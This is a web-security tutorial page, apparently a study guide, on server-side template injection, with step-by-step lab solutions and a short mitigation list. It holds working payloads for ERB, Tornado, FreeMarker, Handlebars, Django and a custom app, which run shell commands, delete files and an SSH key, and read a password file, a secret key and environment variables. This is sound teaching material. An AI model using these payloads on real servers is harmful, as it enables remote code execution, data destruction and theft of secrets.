[Home](../README.md) / [All topics](README.md) / Injection

# Server-side template injection (SSTI)

> **In plain words:** Input becomes part of the page's blueprint and runs on the server.

"Hello, Zeeshan!" says the page. It fills your name into a template. But what if your name is `{{7*7}}` and the page says "Hello, 49"? Then the server just did your homework, and it will do much more.

**On this page:** [So, what is it?](#so-what-is-it) · [Impact: why should you care?](#impact-why-should-you-care) · [Method](#method) · [Labs](#labs) · [List environment variables (Java)](#list-environment-variables-java) · [Mitigation: how do we fix it?](#mitigation-how-do-we-fix-it)

<details>
<summary><b>Jump to a lab (7)</b></summary>

1. [Basic SSTI (ERB, Ruby)](#lab-basic-ssti-erb-ruby)
2. [Code context (Tornado, Python)](#lab-code-context-tornado-python)
3. [Using documentation (FreeMarker, Java)](#lab-using-documentation-freemarker-java)
4. [Unknown language with a known exploit (Handlebars)](#lab-unknown-language-with-a-known-exploit-handlebars)
5. [Information disclosure (Django)](#lab-information-disclosure-django)
6. [Sandboxed environment (FreeMarker)](#lab-sandboxed-environment-freemarker)
7. [Custom exploit](#lab-custom-exploit)

</details>

## So, what is it?

Templates fill pages with data. For example, one template shows "Hello Zeeshan" to one user and "Hello Ali" to another.

- **Safe:** the name is passed to the template as data.
- **Unsafe:** the name is joined into the template itself. An attacker can then enter template code, and the server runs it.

## Impact: why should you care?

If it can do maths, it can do much more:

- Code runs on the server in many template engines.
- Files, passwords and secret keys are read.
- The attacker may take over the server and reach internal systems.

## Method

1. **Detect:** enter a calculation and look for `49` in the reply. Check both plain text and code contexts:

```text
{{7*7}}
${7*7}
#{7*7}
<%= 7*7 %>
```

2. **Identify:** find the template engine from error messages or by comparing which test works.
3. **Exploit:** use the documentation or a known payload for that engine.

## Labs

Every lab begins the same way: find out which engine you're talking to.

In most labs the goal is to delete `/home/carlos/morale.txt`.

### Lab: Basic SSTI (ERB, Ruby)

**Your goal:** Delete the file.

**The method:** The `message` in the URL is placed inside the template.

**Let's do it, step by step**

1. Open the first product. The URL contains `message=Unfortunately...`.
2. Change it to `<%= 7*7 %>`, URL-encoded. The page shows `49`.
3. Run a harmless command:

```text
<%= system("id") %>
```

4. Delete the file:

```text
<%= system("rm /home/carlos/morale.txt") %>
```

### Lab: Code context (Tornado, Python)

**Your goal:** Delete the file.

**The method:** Your input is already inside `{{ }}`, so close it first and then add your own code.

**Let's do it, step by step**

1. Log in, post a comment and choose a preferred name. The request contains `user.name`.
2. Send that request to Repeater and change the value to:

```text
user.name}}{{7*7}}
```

3. Reload the comment. Your name is followed by `49`.
4. Send an invalid value. The error reveals Tornado.
5. Run a command, then reload the comment:

```text
user.name}}{% import os %}{{os.system('rm /home/carlos/morale.txt')
```

### Lab: Using documentation (FreeMarker, Java)

**Your goal:** Delete the file.

**The method:** Find the engine from an error, then look for a dangerous feature in its manual.

**Let's do it, step by step**

1. Edit a product template and add `${foobar}`. The error names FreeMarker.
2. In the documentation, find the `Execute` class, which runs commands.
3. Add this to the template and save:

```text
<#assign ex="freemarker.template.utility.Execute"?new()> ${ ex("rm /home/carlos/morale.txt") }
```

### Lab: Unknown language with a known exploit (Handlebars)

**Your goal:** Delete the file.

**The method:** Identify the engine and use a published payload.

**Let's do it, step by step**

1. Put test characters such as `${{<%[%'"}}%\` in `message`. The error names Handlebars.
2. Search for a Handlebars SSTI payload.
3. Use this one, URL-encoded:

```text
wrtz{{#with "s" as |string|}}
  {{#with "e"}}
    {{#with split as |conslist|}}
      {{this.pop}}
      {{this.push (lookup string.sub "constructor")}}
      {{this.pop}}
      {{#with string.split as |codelist|}}
        {{this.pop}}
        {{this.push "return require('child_process').exec('rm /home/carlos/morale.txt');"}}
        {{this.pop}}
        {{#each conslist}}
          {{#with (string.sub.apply 0 codelist)}}
            {{this}}
          {{/with}}
        {{/each}}
      {{/with}}
    {{/with}}
  {{/with}}
{{/with}}
```

### Lab: Information disclosure (Django)

**Your goal:** Read the framework's secret key.

**The method:** The template can see the `settings` object.

**Let's do it, step by step**

1. Edit a template and add an invalid expression. The error reveals Django.
2. Add `{% debug %}` to list the available objects. `settings` is there.
3. Read the key and submit it:

```text
{{ settings.SECRET_KEY }}
```

### Lab: Sandboxed environment (FreeMarker)

**Your goal:** Read `my_password.txt` in the home folder of `carlos`.

**The method:** `Execute` is blocked, but the `product` object still leads to Java's file functions.

**Let's do it, step by step**

1. Edit a template and confirm that you can use `product`.
2. Use this payload:

```text
${product.getClass().getProtectionDomain().getCodeSource().getLocation().toURI().resolve('/home/carlos/my_password.txt').toURL().openStream().readAllBytes()?join(" ")}
```

3. The reply is a list of numbers. Convert them from ASCII codes to text.
4. Submit the password.

### Lab: Custom exploit

**Your goal:** Delete `/home/carlos/.ssh/id_rsa`.

**The method:** The app's own functions can be called from the template. One reads a file, and another deletes it.

**Let's do it, step by step**

1. Upload an invalid avatar. The error reveals `user.setAvatar()` and the file `/home/carlos/User.php`.
2. Change the preferred name value to read that file through your avatar:

```text
user.setAvatar('/home/carlos/User.php','image/png')
```

3. Reload your comment, then open your avatar. It contains the source code.
4. The code shows `gdprDelete()`, which deletes the avatar file.
5. Set the avatar to the target:

```text
user.setAvatar('/home/carlos/.ssh/id_rsa','image/png')
```

6. Reload the comment, change the value to `user.gdprDelete()` and reload it again.

## List environment variables (Java)

```text
${T(java.lang.System).getenv()}
```

## Mitigation: how do we fix it?

Let's take the calculator away:

- Use templates without logic where possible.
- Do not let users edit or submit templates.
- Pass user input as data only.

---

### Before you go

From 7 times 7 to the whole server. Next, a tiny key with a big effect: Enter.

Previous: [HTML injection](15-html-injection.md) | Next: [CRLF injection](17-crlf-injection.md)
